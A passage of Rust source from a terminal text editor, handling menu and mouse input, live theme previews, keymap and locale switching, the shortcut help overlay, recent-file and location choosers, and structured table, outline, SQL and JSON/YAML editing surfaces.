                        self.open_or_expand_selected();
                    } else if is_dir {
                        self.explorer.toggle_selected();
                    } else {
                        self.preview_selected();
                    }
                }
            }
            _ => {}
        }
    }

    /// Handle a mouse event over the messages dock: the scrollbar column scrolls, the wheel
    /// moves the selection, a click selects a message and a click near the right edge dismisses
    /// it.
    fn messages_mouse(&mut self, mouse: MouseEvent) {
        let area = self.layout.messages;
        let inner_top = area.y.plus(1);
        // Scrollbar (rightmost column) press/drag scrolls the message list.
        let total = self.messages.items.len();
        let viewport = usize::from(area.height.minus(1));
        let sb_shown = self.settings.viewport.show_scrollbar && total > viewport && area.width > 1;
        let sb_col = area.x.plus(area.width.minus(1));
        if sb_shown
            && mouse.column == sb_col
            && matches!(
                mouse.kind,
                MouseEventKind::Down(MouseButton::Left) | MouseEventKind::Drag(MouseButton::Left)
            )
        {
            self.focus = Focus::Messages;
            let sb_rect = Rect {
                x: sb_col,
                y: inner_top,
                width: 1,
                height: area.height.minus(1),
            };
            self.messages.selected =
                crate::ui::scrollbar_pos_from_row(sb_rect, mouse.row, total.minus(1));
            return;
        }
        match mouse.kind {
            MouseEventKind::ScrollUp => self.messages.up(),
            MouseEventKind::ScrollDown => self.messages.down(),
            MouseEventKind::Down(MouseButton::Left) => {
                self.focus = Focus::Messages;
                if mouse.row >= inner_top {
                    let idx = usize::from(mouse.row.minus(inner_top));
                    if idx < self.messages.items.len() {
                        self.messages.selected = idx;
                        // Clicking near the right edge hits the close "x".
                        if mouse.column >= area.x.plus(area.width.minus(3)) {
                            self.messages.close_selected();
                        }
                    }
                }
            }
            _ => {}
        }
    }

    /// Activate the tab under screen column `col` of the tab strip (promoting a preview tab); a
    /// click on a divider or beyond the last tab does nothing.
    fn tab_click(&mut self, col: u16) {
        let mut x = crate::ui::tabs_origin(self, self.layout.tabs);
        for (i, tab) in self.editor.tabs.iter().enumerate() {
            // Display cells, as the tab strip draws it: a translated "untitled"
            // or a file name in CJK is wider than its character count.
            let w = u16::try_from(unicode_width::UnicodeWidthStr::width(tab.title().as_str()))
                .unwrap_or(u16::MAX);
            if col >= x && col < x.plus(w) {
                self.editor.active = i;
                self.editor.promote_active();
                self.focus = Focus::Editor;
                return;
            }
            x = x.plus(w.plus(3)); // title + " │ " divider
        }
    }

    /// Handle a left click at column `col` of the menu bar: the right-aligned dock toggles
    /// first, otherwise open or switch to the menu title under the pointer.
    fn menu_click(&mut self, col: u16) {
        // Right-aligned dock toggles take priority over menu hit-testing.
        let (left_dock, right_dock) =
            crate::ui::dock_toggle_cols_for(self.layout.menu, crate::ui::layout_mirrored(self));
        if col == left_dock {
            self.run_action("view.explorer");
            return;
        }
        if col == right_dock {
            self.run_action("view.messages");
            return;
        }
        if let Some(i) = self.top_menu_index_at(col) {
            self.toggle_menu(i);
        }
    }

    /// Open top-level menu `i`, or close the menu bar when that menu is already
    /// the open one. Menu names toggle: naming the open menu again — by click or
    /// by `Alt+<letter>` mnemonic — dismisses it, while naming another switches.
    fn toggle_menu(&mut self, i: usize) {
        if self.menu.open == Some(i) {
            self.close_menu();
        } else {
            self.menu.open_index(i);
        }
    }

    /// Index of the top-level menu whose title spans column `col`, if any.
    fn top_menu_index_at(&self, col: u16) -> Option<usize> {
        let mirrored = crate::ui::layout_mirrored(self);
        let defs = self.menu.defs();
        (0..defs.len()).find(|&i| {
            let bar = self.layout.menu;
            let x = crate::ui::menu_title_x_in(defs, bar, i, mirrored);
            col >= x && col < x.plus(crate::ui::menu_title_width_in(defs, bar, i))
        })
    }

    /// If `action` is a `view.theme:<name>` item, apply that theme live as a
    /// hover preview (without persisting it); [`Self::close_menu`] reverts to the
    /// committed theme when the menu closes.
    fn preview_menu_theme(&mut self, action: &str) {
        let Some(name) = action.strip_prefix("view.theme:") else {
            return;
        };
        // Already previewing this theme — avoid re-reading themes from disk.
        if self.theme_preview.as_deref() == Some(name) {
            return;
        }
        if let Some(theme) = Self::available_custom_themes()
            .into_iter()
            .find(|t| t.name == name)
        {
            crate::theme_model::apply(&theme);
            self.editor.refresh_theme();
            self.theme_preview = Some(name.to_string());
        }
    }

    /// Close the menu bar, reverting any live theme hover-preview to the
    /// committed theme (`settings.theme`).
    fn close_menu(&mut self) {
        self.menu.close();
        self.revert_theme_preview();
    }

    // ----- menu -----------------------------------------------------------

    /// Handle a key while a menu is open: arrows navigate (previewing themes as the cursor
    /// passes them), Enter runs the item and closes the menu, Esc backs out one submenu level
    /// at a time.
    fn menu_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Left => self.menu.left(),
            KeyCode::Right => {
                self.menu.right();
                self.preview_current_theme();
            }
            KeyCode::Up => {
                self.menu.up();
                self.preview_current_theme();
            }
            KeyCode::Down => {
                self.menu.down();
                self.preview_current_theme();
            }
            KeyCode::Enter => {
                if let Some(action) = self.menu.enter() {
                    self.run_action(action);
                    self.close_menu();
                }
            }
            KeyCode::Esc => {
                if self.menu.subsub_open {
                    self.menu.subsub_open = false;
                    self.menu.subsub = None;
                } else if self.menu.sub.is_some() {
                    self.menu.sub = None;
                    self.revert_theme_preview();
                } else {
                    self.close_menu();
                }
            }
            KeyCode::F(10) => self.close_menu(),
            // Menu-bar mnemonics keep working while a dropdown is open: the open
            // menu's own letter closes it, another menu's letter switches to it.
            KeyCode::Char(c) if Self::alt(&key) => {
                if let Some(i) = menu_index_for_alt(self.menu.defs(), c) {
                    self.toggle_menu(i);
                }
            }
            // Type-ahead: a plain letter jumps to the next matching item.
            KeyCode::Char(c) if !Self::ctrl(&key) && !Self::alt(&key) => {
                self.menu.type_ahead(c);
                self.preview_current_theme();
            }
            _ => {}
        }
    }

    /// Preview the theme of the currently-highlighted submenu item, if it is a
    /// `view.theme:<name>` entry (for keyboard navigation, mirroring hover).
    fn preview_current_theme(&mut self) {
        if let (Some(sidx), Some(items)) = (self.menu.sub, self.menu.submenu_items())
            && let Some(it) = items.get(sidx)
        {
            self.preview_menu_theme(it.action);
        }
    }

    /// Revert a live theme hover/keyboard preview to the committed theme.
    fn revert_theme_preview(&mut self) {
        if self.theme_preview.take().is_some() {
            Self::apply_saved_theme(&Self::effective_theme(&self.settings));
            self.editor.refresh_theme();
        }
    }

    // ----- theme chooser --------------------------------------------------

    /// Custom themes available to choose from: those installed in the user's
    /// themes directory first (so they win on a name clash), then the themes
    /// bundled into the binary.
    fn available_custom_themes() -> Vec<crate::theme::CustomTheme> {
        let mut themes =
            Settings::themes_dir().map_or_default(|d| crate::theme_model::load_custom_themes(&d));
        themes.extend(bundled_themes());
        themes
    }

    /// Apply a persisted theme value by name (case-insensitive, so the default
    /// `"dark"` matches the bundled `Dark`). Falls back to `Dark`, then to the
    /// first available theme.
    /// The concrete theme name for `settings.theme`: `"auto"` resolves to
    /// `theme_light` or `theme_dark` by the terminal background found at startup
    /// (T579); any other value is returned as is.
    fn effective_theme(settings: &Settings) -> String {
        crate::theme_model::background::resolve_theme(
            &settings.theme,
            &settings.theme_light,
            &settings.theme_dark,
            crate::theme_model::background::detected(),
        )
    }

    /// Apply the theme named by the `theme` setting, scanning the custom-themes directory; see
    /// [`Self::apply_saved_theme_from`].
    fn apply_saved_theme(value: &str) {
        Self::apply_saved_theme_from(value, &Self::available_custom_themes());
    }

    /// Like [`Self::apply_saved_theme`], given an already-scanned theme list —
    /// `build_core` (startup) needs the same list right afterward to populate
    /// the View → Theme submenu, and scanning the themes directory (real
    /// filesystem I/O, T122) is wasted work to do twice on the startup path.
    fn apply_saved_theme_from(value: &str, themes: &[crate::theme::CustomTheme]) {
        let value = crate::theme_model::single_color::current_name(value);
        let chosen = themes
            .iter()
            .find(|t| t.name.eq_ignore_ascii_case(value))
            .or_else(|| themes.iter().find(|t| t.name.eq_ignore_ascii_case("dark")))
            .or_else(|| themes.first())
            .cloned();
        crate::theme::set_custom(chosen);
    }

    /// Apply the theme with display `name` (chosen from the View → Theme submenu),
    /// persist it, and restyle the editor. Unknown names are ignored.
    fn set_theme_by_name(&mut self, name: &str) {
        let Some(theme) = Self::available_custom_themes()
            .into_iter()
            .find(|t| t.name == name)
        else {
            return;
        };
        crate::theme_model::apply(&theme);
        self.editor.refresh_theme();
        self.settings.theme.clone_from(&theme.name);
        // The committed theme is now the baseline; no preview to revert.
        self.theme_preview = None;
        self.status = t!("status.theme", theme = theme.name).to_string();
    }

    // ----- info dialog ----------------------------------------------------

    /// Open a dialog whose body is a selectable/copyable text field.
    fn open_text_dialog(&mut self, title: String, text: &str) {
        self.dialog = Some(Dialog {
            title,
            body: text.to_string(),
            editor: Some(crate::editor::text_field(text)),
        });
    }

    /// The dialog's text-field rectangle, clamped to a width the editor can
    /// safely scroll within (mirrors [`App::editor_view`]).
    fn dialog_field_area(&self) -> Rect {
        let r = self.layout.dialog_body;
        Rect {
            width: r.width.max(MIN_EDITOR_WIDTH),
            height: r.height.max(1),
            ..r
        }
    }

    // ----- locale ---------------------------------------------------------

    /// Apply the locale with the given `code` (from the View → Locale submenu),
    /// persist it, and update the UI language. Unknown codes are ignored.
    fn set_locale_by_code(&mut self, code: &str) {
        let Some(loc) = crate::locale_model::by_code(code) else {
            return;
        };
        rust_i18n::set_locale(loc.code);
        self.settings.locale = loc.code.to_string();
        self.relocalize_scripts();
        self.status = t!("status.locale", language = loc.code).to_string();
    }

    // ----- keymap ---------------------------------------------------------

    /// Apply the keymap with the given `id` (from the View → Keymap submenu),
    /// persist it, and reset per-keymap session state. Unknown ids are ignored.
    fn set_keymap(&mut self, id: &str) {
        let Some(km) = crate::keymap_model::by_id(id) else {
            return;
        };
        self.settings.keymap = km.id.to_string();
        self.reset_keymap_modes();
        self.status = t!("status.keymap", keymap = km.id).to_string();
    }

    // ----- time zone ------------------------------------------------------

    /// Apply the time zone with the given canonical `name` (from the View → Time
    /// Zone submenu), persist it, and update the app-wide active zone. Unknown
    /// names are ignored.
    fn set_time_zone_by_name(&mut self, name: &str) {
        if crate::time_zone_model::set_active(name) {
            self.settings.time_zone = name.to_string();
            self.status = t!("status.time_zone", zone = name).to_string();
        }
    }

    /// Reset per-keymap session state (Emacs chord prefix, Vim mode/command line)
    /// so a freshly chosen keymap starts clean — Vim begins in Normal mode.
    fn reset_keymap_modes(&mut self) {
        self.emacs_chord = EmacsChord::None;
        self.table_chord = None;
        self.flags.remove(AppFlags::MODAL_INSERT);
        self.modal_mode = vix_modal::Mode::Normal;
        self.modal_count.reset();
        self.modal_pending = ModalPending::None;
        self.modal_pending_find = None;
        self.vi_search_origin = None;
        self.modal_pending_operator = None;
        self.modal_operator_count = 1;
        self.modal_active_register = None;
        self.modal_pending_text_object = None;
        self.modal_recording.clear();
        self.modal_last_change.clear();
        self.modal_last_change_insert.clear();
        self.modal_recording_seq = None;
        self.modal_insert_record = None;
        self.helix = helix::HelixState::default();
        self.vim_cmd = None;
        self.spacemacs_leader = None;
        self.vim_pending = None;
    }

    // ----- recent-files chooser -------------------------------------------

    /// Open the recent-files chooser, listing the saved recent paths that still
    /// exist. Does nothing (just a status note) when there are none.
    /// Open the keyboard-shortcut overlay (Help → Keyboard Shortcuts…, F1)
    /// over every active shortcut.
    fn open_help(&mut self) {
        self.help = Some(crate::keyboard_shortcut_panel::Panel::open(
            self.shortcut_rows(),
        ));
    }

    /// Every active keyboard shortcut as an action-name/key-combo row: a
    /// few purely-informational rows with no action id of their own
    /// (`ROWS`), every menu-item accelerator, and the active keymap's
    /// chord tables (the Spacemacs leader, the Emacs `Ctrl X` map). Titles
    /// come from [`Self::action_title`] — a menu label, else the
    /// `vix_action_catalog` entry for ids with no menu leaf (T147).
    /// Deduplicated on (action, keys), first source wins.
    fn shortcut_rows(&self) -> Vec<crate::keyboard_shortcut_panel::Shortcut> {
        use crate::keyboard_shortcut_panel::Shortcut;
        let mut out: Vec<Shortcut> = Vec::new();
        let mut seen = std::collections::HashSet::new();
        let mut add = |action: String, keys: String| {
            if !keys.is_empty() && seen.insert((action.to_lowercase(), keys.to_lowercase())) {
                out.push(Shortcut { action, keys });
            }
        };
        for r in crate::keyboard_shortcut_panel::ROWS {
            add(t!(r.desc).to_string(), r.keys.to_string());
        }
        for menu in crate::menu::menus() {
            collect_menu_shortcuts(menu.items, &mut add);
        }
        // Every keymap dispatches through global_shared_key identically
        // (T104g), so its bindings are shown regardless of the active
        // keymap, unlike the per-keymap match below.
        for b in vix_keybindings::SHARED {
            add(
                Self::action_title(b.action_id),
                modifier_token_display(b.key_token),
            );
        }
        match self.settings.keymap.as_str() {
            "spacemacs" => {
                for b in Self::spacemacs_leader_bindings() {
                    let keys = std::iter::once("SPC".to_string())
                        .chain(b.key_token.chars().map(|c| display_key(&c.to_string())))
                        .collect::<Vec<_>>()
                        .join(" ");
                    add(Self::action_title(b.action_id), keys);
                }
                // Spacemacs's own Normal mode dispatches through the very
                // same `vim_normal_key` the "vi" keymap uses (T560) — show
                // its inherited vocabulary too, not just the leader chords,
                // so F1 doesn't silently omit most of what a Spacemacs user
                // actually has bound.
                for (action, keys) in Self::table_rows_for("vi") {
                    add(action, keys);
                }
            }
            id @ ("vi" | "emacs" | "vscode-macos" | "vscode-windows" | "intellij-macos"
            | "intellij-windows" | "eclipse" | "sublime" | "zed" | "fresh" | "ttt"
            | "helix" | "apple") => {
                for (action, keys) in Self::table_rows_for(id) {
                    add(action, keys);
                }
            }
            _ => {}
        }
        out
    }

    /// Every `(action title, key display)` pair from every context of every
    /// `vix_keybindings::TABLES` entry for keymap id `id` — the F1 help
    /// overlay's per-keymap rows (T560). A plain owned `Vec`, not a closure
    /// capturing `shortcut_rows`'s own `add` callback, specifically so it
    /// can be called more than once within that function (once generically,
    /// once for Spacemacs's inherited "vi" vocabulary) without two
    /// simultaneous mutable borrows of `add` fighting each other. Emacs is
    /// the only id with more than one context (its chord tables, T104a);
    /// the rest have only ever had one ("", T104c–g) — one shape covers
    /// both since T145, `ctx.name` being empty for single-context keymaps
    /// makes building a prefix from it a no-op for them, not special-cased
    /// away.
    fn table_rows_for(id: &str) -> Vec<(String, String)> {
        let mut rows = Vec::new();
        for table in vix_keybindings::TABLES.iter().filter(|t| t.keymap_id == id) {
            for ctx in table.contexts {
                let prefix: String = ctx
                    .name
                    .split(' ')
                    .filter(|s| !s.is_empty())
                    .map(modifier_token_display)
                    .collect::<Vec<_>>()
                    .join(" ");
                for b in ctx.bindings {
                    let key_display = modifier_token_display(b.key_token);
                    let keys = if prefix.is_empty() {
                        key_display
                    } else {
                        format!("{prefix} {key_display}")
                    };
                    rows.push((Self::action_title(b.action_id), keys));
                }
            }
        }
        rows
    }

    /// The translated title for an action id: its menu label when a menu
    /// item runs it, else its [`vix_action_catalog`] title (T147), else the
    /// raw id itself (matching what the which-key popup shows).
    fn action_title(action: &str) -> String {
        // Depth-first search of the menu tree for the item that runs `action`.
        fn find(items: &[crate::menu::Item], action: &str) -> Option<String> {
            for it in items {
                if let Some(sub) = it.submenu {
                    if let Some(label) = find(sub, action) {
                        return Some(label);
                    }
                } else if it.action == action {
                    return Some(it.label());
                }
            }
            None
        }
        crate::menu::menus()
            .iter()
            .find_map(|m| find(m.items, action))
            .or_else(|| vix_action_catalog::title_key(action).map(|key| t!(key).to_string()))
            .or_else(|| {
                vix_action_catalog::dynamic_title_key(action)
                    .map(|(key, mnemonic)| t!(key, mnemonic = mnemonic).to_string())
            })
            .unwrap_or_else(|| action.to_string())
    }

    /// Mouse handling for the keyboard-shortcut overlay: the wheel scrolls;
    /// a click on a column header sorts by it (again to flip the direction).
    fn help_mouse(&mut self, mouse: MouseEvent) {
        use crate::keyboard_shortcut_panel::Column;
        match mouse.kind {
            MouseEventKind::ScrollUp => {
                if let Some(h) = self.help.as_mut() {
                    h.scroll_up(3);
                }
            }
            MouseEventKind::ScrollDown => {
                if let Some(h) = self.help.as_mut() {
                    h.scroll_down(3);
                }
            }
            MouseEventKind::Down(MouseButton::Left) => {
                let headers = self.layout.help_headers;
                let col = if rect_contains(headers[0], mouse.column, mouse.row) {
                    Some(Column::Action)
                } else if rect_contains(headers[1], mouse.column, mouse.row) {
                    Some(Column::Keys)
                } else {
                    None
                };
                if let (Some(col), Some(h)) = (col, self.help.as_mut()) {
                    h.toggle_sort(col);
                }
            }
            _ => {}
        }
    }

    /// Open the file browser (File → Open…) in the active file's folder when
    /// that file is in the workspace, else at the workspace root.
    fn open_file_browser(&mut self) {
        let dir = self
            .active_path()
            .and_then(|p| p.parent().map(Path::to_path_buf))
            .filter(|d| d.starts_with(&self.root) && crate::authority::current().is_dir(d))
            .unwrap_or_else(|| self.root.clone());
        self.file_browser = Some(crate::file_browser_panel::Panel::open(&dir));
    }

    /// Act on the file browser's highlighted row: open a file in the editor
    /// (closing the browser), or re-root the browser into a directory.
    fn file_browser_open_selected(&mut self) {
        let Some(fb) = self.file_browser.as_mut() else {
            return;
        };
        // A ":line[:col]" query suffix jumps after opening, like the Open prompt.
        let target = fb.target();
        // A typed path (`docs/x.org`, `~/notes/a.org`, `/etc/hosts`) opens
        // that file, even a new one, or moves into that folder.
        // Nothing matches a plain name: open it in the folder shown, as a new
        // file if need be (nothing is written until it is saved).
        let typed = fb.path_target().or_else(|| {
            let name = fb.query.trim();
            (!name.is_empty() && fb.is_empty()).then(|| fb.resolve(name))
        });
        if let Some(path) = &typed
            && crate::authority::current().is_dir(path)
        {
            fb.set_root(path.clone());
            return;
        }
        if let Some(path) = typed.or_else(|| fb.activate()) {
            self.file_browser = None;
            self.with_jump(|s| {
                if s.open_target(&path)
                    && let Some((line, col)) = target
                {
                    let area = s.editor_view();
                    s.editor.goto(line, Some(col), area);
                }
                s.focus = Focus::Editor;
            });
        }
    }

    /// Handle a mouse event over the file browser panel: the wheel moves the selection and a
    /// left click selects the row and opens it.
    fn file_browser_mouse(&mut self, mouse: MouseEvent) {
        match mouse.kind {
            MouseEventKind::ScrollUp => {
                if let Some(fb) = self.file_browser.as_mut() {
                    fb.up();
                }
            }
            MouseEventKind::ScrollDown => {
                if let Some(fb) = self.file_browser.as_mut() {
                    fb.down();
                }
            }
            MouseEventKind::Down(MouseButton::Left) => {
                let r = self.layout.file_browser;
                if !rect_contains(r, mouse.column, mouse.row) {
                    return;
                }
                let mut hit = false;
                if let Some(fb) = self.file_browser.as_mut() {
                    let idx = fb.scroll.plus(usize::from(mouse.row.minus(r.y)));
                    if idx < fb.len() {
                        fb.selected = idx;
                        hit = true;
                    }
                }
                // A click selects the row and opens it, like the recent chooser.
                if hit {
                    self.file_browser_open_selected();
                }
            }
            _ => {}
        }
    }

    /// Open the recent-files chooser over the persisted list, dropping files that no longer
    /// exist and attaching size and timestamps; with nothing left only a status message is
    /// shown.
    fn open_recent_chooser(&mut self) {
        let auth = crate::authority::current();
        let entries: Vec<RecentEntry> = self
            .settings
            .recent_files
            .iter()
            .map(PathBuf::from)
            .filter(|p| auth.is_file(p))
            .map(|path| {
                use crate::file_browser_panel::unix_secs;
                let meta = auth.metadata(&path).ok();
                RecentEntry {
                    size: meta.as_ref().map_or(0, |m| m.len),
                    created: meta.as_ref().and_then(|m| unix_secs(m.created)),
                    modified: meta.as_ref().and_then(|m| unix_secs(m.modified)),
                    path,
                }
            })
            .collect();
        if entries.is_empty() {
            self.status = t!("status.no_recent").to_string();
            return;
        }
        self.chooser.open_recent(RecentChooser {
            entries,
            selected: 0,
        });
    }

    /// Handle a key in the recent-files chooser: Up/Down move (wrapping), Enter opens the file,
    /// Esc closes.
    fn recent_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => {
                if let Some(rc) = self.chooser.recent_mut() {
                    let n = rc.entries.len();
                    rc.selected = vix_list_state::wrap_up(rc.selected, n);
                }
            }
            KeyCode::Down => {
                if let Some(rc) = self.chooser.recent_mut() {
                    rc.selected = vix_list_state::wrap_down(rc.selected, rc.entries.len());
                }
            }
            KeyCode::Enter => self.open_selected_recent(),
            KeyCode::Esc => {
                self.chooser = None;
            }
            _ => {}
        }
    }

    /// Open the highlighted recent file and close the chooser.
    fn open_selected_recent(&mut self) {
        if let Some(rc) = self.chooser.take_recent()
            && let Some(path) = rc.entries.get(rc.selected).map(|e| e.path.clone())
        {
            self.with_jump(|s| {
                s.open_path(&path, false);
                s.focus = Focus::Editor;
            });
        }
    }

    /// Handle a mouse event in the recent-files chooser: a click selects the row and opens it.
    fn recent_mouse(&mut self, mouse: MouseEvent) {
        if let Some(idx) = self.chooser_row(mouse)
            && let Some(rc) = self.chooser.recent_mut()
            && idx < rc.entries.len()
        {
            // A click selects the row and opens it (no live preview to
            // justify a two-step interaction).
            rc.selected = idx;
            self.open_selected_recent();
        }
    }

    /// Open the recent-locations (jump list) chooser, listing the position
    /// history most-recent first with consecutive duplicates removed.
    fn open_location_chooser(&mut self) {
        let mut entries: Vec<Location> = Vec::new();
        for loc in self.nav_history.iter().rev() {
            if entries.last() != Some(loc) {
                entries.push(loc.clone());
            }
        }
        if entries.is_empty() {
            self.status = t!("status.no_recent_locations").to_string();
            return;
        }
        self.chooser.open_location(LocationChooser {
            entries,
            selected: 0,
        });
    }

    /// Handle a key in the location (bookmark) chooser: Up/Down move (wrapping), Enter jumps
    /// there, Esc closes.
    fn location_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => {
                if let Some(lc) = self.chooser.location_mut() {
                    let n = lc.entries.len();
                    lc.selected = vix_list_state::wrap_up(lc.selected, n);
                }
            }
            KeyCode::Down => {
                if let Some(lc) = self.chooser.location_mut() {
                    lc.selected = vix_list_state::wrap_down(lc.selected, lc.entries.len());
                }
            }
            KeyCode::Enter => self.open_selected_location(),
            KeyCode::Esc => {
                self.chooser = None;
            }
            // A bookmark's mnemonic jumps to its row (T936).
            KeyCode::Char(c) if !Self::ctrl(&key) && !Self::alt(&key) => {
                if let Some(row) = self.location_row_for_mnemonic(c)
                    && let Some(lc) = self.chooser.location_mut()
                {
                    lc.selected = row;
                    self.open_selected_location();
                }
            }
            _ => {}
        }
    }

    /// Jump to the highlighted location and close the chooser.
    fn open_selected_location(&mut self) {
        if let Some(lc) = self.chooser.take_location()
            && let Some(loc) = lc.entries.get(lc.selected).cloned()
        {
            self.navigate_to(&loc);
        }
    }

    /// Handle a mouse event in the location chooser: a click selects the row and jumps there.
    fn location_mouse(&mut self, mouse: MouseEvent) {
        if let Some(idx) = self.chooser_row(mouse)
            && let Some(lc) = self.chooser.location_mut()
            && idx < lc.entries.len()
        {
            lc.selected = idx;
            self.open_selected_location();
        }
    }

    // ----- chooser mouse --------------------------------------------------

    /// The row index a mouse event lands on within the open chooser's list
    /// rectangle, or `None` if it is outside the list.
    fn chooser_row(&self, mouse: MouseEvent) -> Option<usize> {
        crate::app::hit::left_click_row(self.layout.chooser, mouse)
    }

    // ----- Nerd Font palette ----------------------------------------------

    // ----- ASCII panel ----------------------------------------------------

    /// Open the table editor on the active buffer, parsed as CSV or TSV (per the
    /// file extension; CSV by default). Warns when there is no editable buffer.
    fn open_edit_table(&mut self) {
        let Some(tab) = self.editor.active_tab() else {
            self.messages
                .warn(t!("msg.edit_table_no_buffer").to_string());
            return;
        };
        if tab.is_image() {
            self.messages
                .warn(t!("msg.edit_table_no_buffer").to_string());
            return;
        }
        let tsv = tab
            .path
            .as_ref()
            .and_then(|p| p.extension())
            .and_then(|e| e.to_str())
            .is_some_and(|e| e.eq_ignore_ascii_case("tsv"));
        let text = tab.text();
        self.edit
            .open_edit_table(crate::edit_table::Grid::from_text(&text, tsv));
    }

    /// Route a key to the open table editor and act on its outcome.
    fn edit_table_key(&mut self, key: KeyEvent) {
        let page = usize::from(self.layout.edit_table.height).minus(1).max(1);
        let outcome = match self.edit.edit_table_mut() {
            Some(grid) => grid.handle_key(key, page),
            None => return,
        };
        match outcome {
            crate::edit_table::Outcome::Close => self.edit.close_edit_table(),
            crate::edit_table::Outcome::Save => self.save_edit_table(),
            crate::edit_table::Outcome::Consumed => {}
        }
    }

    /// Serialize the table editor back into the active buffer and save it,
    /// reusing the normal file-save flow (which handles Save As when untitled).
    fn save_edit_table(&mut self) {
        let Some(grid) = self.edit.edit_table_mut() else {
            return;
        };
        let text = grid.to_text();
        if let Some(tab) = self.editor.active_tab_mut() {
            tab.editor.set_content(&text);
            tab.dirty = true;
        }
        grid.mark_saved();
        self.run_action("file.save");
    }

    /// Open the outline editor on the active buffer (parsed as an indented
    /// outline). Warns when there is no editable buffer.
    fn open_edit_outline(&mut self) {
        let Some(tab) = self.editor.active_tab() else {
            self.messages
                .warn(t!("msg.edit_outline_no_buffer").to_string());
            return;
        };
        if tab.is_image() {
            self.messages
                .warn(t!("msg.edit_outline_no_buffer").to_string());
            return;
        }
        let text = tab.text();
        self.edit
            .open_edit_outline(crate::edit_outline::Tree::from_text(&text));
    }

    /// Route a key to the open outline editor and act on its outcome.
    fn edit_outline_key(&mut self, key: KeyEvent) {
        let page = usize::from(self.layout.edit_outline.height).minus(1).max(1);
        let outcome = match self.edit.edit_outline_mut() {
            Some(tree) => tree.handle_key(key, page),
            None => return,
        };
        match outcome {
            crate::edit_outline::Outcome::Close => self.edit.close_edit_outline(),
            crate::edit_outline::Outcome::Save => self.save_edit_outline(),
            crate::edit_outline::Outcome::Consumed => {}
        }
    }

    /// Serialize the outline editor back into the active buffer and save it,
    /// reusing the normal file-save flow (which handles Save As when untitled).
    fn save_edit_outline(&mut self) {
        let Some(tree) = self.edit.edit_outline_mut() else {
            return;
        };
        let text = tree.to_text();
        if let Some(tab) = self.editor.active_tab_mut() {
            tab.editor.set_content(&text);
            tab.dirty = true;
        }
        tree.mark_saved();
        self.run_action("file.save");
    }

    /// Dispatch a `tools.edit_*` edit-surface action. Returns `true` if handled.
    fn open_edit_surface(&mut self, action: &str) -> bool {
        match action {
            "tools.edit_table" => self.open_edit_table(),
            "tools.edit_outline" => self.open_edit_outline(),
            #[cfg(feature = "sql")]
            "tools.edit_sql" => self.open_edit_sql(),
            "tools.edit_json" => self.open_edit_value(crate::edit_value::Format::Json),
            "tools.edit_yaml" => self.open_edit_value(crate::edit_value::Format::Yaml),
            "tools.edit_bytes" => self.open_edit_bytes(),
            "tools.edit_notebook" => self.open_edit_notebook(),
            _ => return false,
        }
        true
    }

    /// Open the SQL statement editor on the active buffer.
    #[cfg(feature = "sql")]
    fn open_edit_sql(&mut self) {
        let Some(tab) = self.editor.active_tab() else {
            self.messages.warn(t!("msg.edit_sql_no_buffer").to_string());
            return;
        };
        if tab.is_image() {
            self.messages.warn(t!("msg.edit_sql_no_buffer").to_string());
            return;
        }
        let text = tab.text();
        self.edit
            .open_edit_sql(crate::edit_sql::Editor::from_text(&text));
    }

    /// Route a key to the open SQL editor and act on its outcome.
    #[cfg(feature = "sql")]
    fn edit_sql_key(&mut self, key: KeyEvent) {
        let page = usize::from(self.layout.edit_sql.height).minus(1).max(1);
        let outcome = match self.edit.edit_sql_mut() {
            Some(editor) => editor.handle_key(key, page),
            None => return,
        };
        match outcome {
            crate::edit_sql::Outcome::Close => self.edit.close_edit_sql(),
            crate::edit_sql::Outcome::Save => self.save_edit_sql(),
            crate::edit_sql::Outcome::Consumed => {}
        }
    }

    /// Serialize the SQL editor back into the active buffer and save it.
    #[cfg(feature = "sql")]
    fn save_edit_sql(&mut self) {
        let Some(editor) = self.edit.edit_sql_mut() else {
            return;
        };
        let text = editor.to_text();
        if let Some(tab) = self.editor.active_tab_mut() {
            tab.editor.set_content(&text);
            tab.dirty = true;
        }
        editor.mark_saved();
        self.run_action("file.save");
    }

    /// Open the structured-value editor (JSON or YAML) on the active buffer.
    /// Warns when there is no buffer or it does not parse in `format`.
    fn open_edit_value(&mut self, format: crate::edit_value::Format) {
        let Some(tab) = self.editor.active_tab() else {
            self.messages
                .warn(t!("msg.edit_value_no_buffer").to_string());
            return;
        };
        if tab.is_image() {
            self.messages
                .warn(t!("msg.edit_value_no_buffer").to_string());
            return;
        }
        match crate::edit_value::Tree::from_text(&tab.text(), format) {
            Ok(tree) => self.edit.open_edit_value(tree),
            Err(e) => self
                .messages
                .warn(t!("msg.edit_value_parse", error = e.to_string()).to_string()),
        }
    }

    /// Route a key to the open structured-value editor and act on its outcome.
    fn edit_value_key(&mut self, key: KeyEvent) {
        let page = usize::from(self.layout.edit_value.height).minus(1).max(1);
        let outcome = match self.edit.edit_value_mut() {
            Some(tree) => tree.handle_key(key, page),
            None => return,
        };
        match outcome {
            crate::edit_value::Outcome::Close => self.edit.close_edit_value(),
            crate::edit_value::Outcome::Save => self.save_edit_value(),
            crate::edit_value::Outcome::Consumed => {}
        }
    }

    /// Serialize the structured-value editor back into the active buffer and save.
    fn save_edit_value(&mut self) {
        let Some(tree) = self.edit.edit_value_mut() else {
            return;
        };
        let text = match tree.save_text() {
            Ok(text) => text,
            // Never save an empty file, or one that lost or repeats a key,
            // over the user's data (T850).
            Err(crate::edit_value::SaveError::DuplicateKey { key }) => {
                self.messages
                    .warn(t!("msg.edit_value_duplicate_key", key = key).to_string());
                return;
            }
            Err(crate::edit_value::SaveError::ComplexKey) => {
                self.messages
                    .warn(t!("msg.edit_value_complex_key").to_string());
                return;
            }
            Err(crate::edit_value::SaveError::LoneTaggedKey { key }) => {
                self.messages
                    .warn(t!("msg.edit_value_lone_tagged_key", key = key).to_string());
                return;
            }
            Err(crate::edit_value::SaveError::UnwritableTag { tag }) => {
                self.messages
                    .warn(t!("msg.edit_value_unwritable_tag", tag = tag).to_string());
                return;
            }
            Err(e) => {
                self.messages
                    .warn(t!("msg.edit_value_serialize", error = e.to_string()).to_string());
                return;
            }
        };
        if let Some(tab) = self.editor.active_tab_mut() {
            tab.editor.set_content(&text);
            tab.dirty = true;
        }
        tree.mark_saved();
        self.run_action("file.save");
    }

    /// Open the byte (hex) editor on the active buffer's bytes. Warns when there
    /// is no editable buffer.
    fn open_edit_bytes(&mut self) {
        let Some(tab) = self.editor.active_tab() else {
